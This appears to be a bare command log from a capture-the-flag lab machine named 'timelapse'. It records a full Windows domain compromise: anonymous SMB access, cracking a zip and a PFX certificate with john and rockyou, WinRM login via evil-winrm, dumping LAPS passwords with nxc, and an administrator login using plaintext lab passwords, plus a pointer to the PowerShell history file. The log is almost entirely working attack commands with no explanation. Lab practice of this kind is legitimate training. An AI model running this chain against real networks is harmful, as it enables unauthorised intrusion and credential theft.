
└─$ smbclient //10.129.37.242/Shares -N                                                                                    
└─$ zip2john winrm_backup.zip > hash.txt        

└─$ john --format=pkzip --wordlist=/usr/share/wordlists/rockyou.txt hash.txt                     
└─$ unzip winrm_backup.zip                                                                       
└─$ pfx2john legacyy_dev_auth.pfx > hash2.txt                                                    
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt hash2.txt                                   
└─$ openssl pkcs12 -in legacyy_dev_auth.pfx -out certificate.pem                                 


└─$ openssl pkcs12 -in legacyy_dev_auth.pfx -out certificate.pem                                     

└─$ evil-winrm -i 10.129.37.242 -c certificate.pem -k certificate.pem -S                             


└─$ evil-winrm -i 10.129.37.242 -u svc_deploy -p 'E3R$Q62^12p7PLlC%KWaxuaV' -S                       

└─$ nxc ldap 10.129.37.242 -d timelapse.htb -u svc_deploy -p 'E3R$Q62^12p7PLlC%KWaxuaV' --module laps

─$ evil-winrm -i 10.129.37.242 -u administrator -p 'ztZBbB4mEXR1@ibZ6uZ7{(AP' -S

powershell history - 

`$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`.
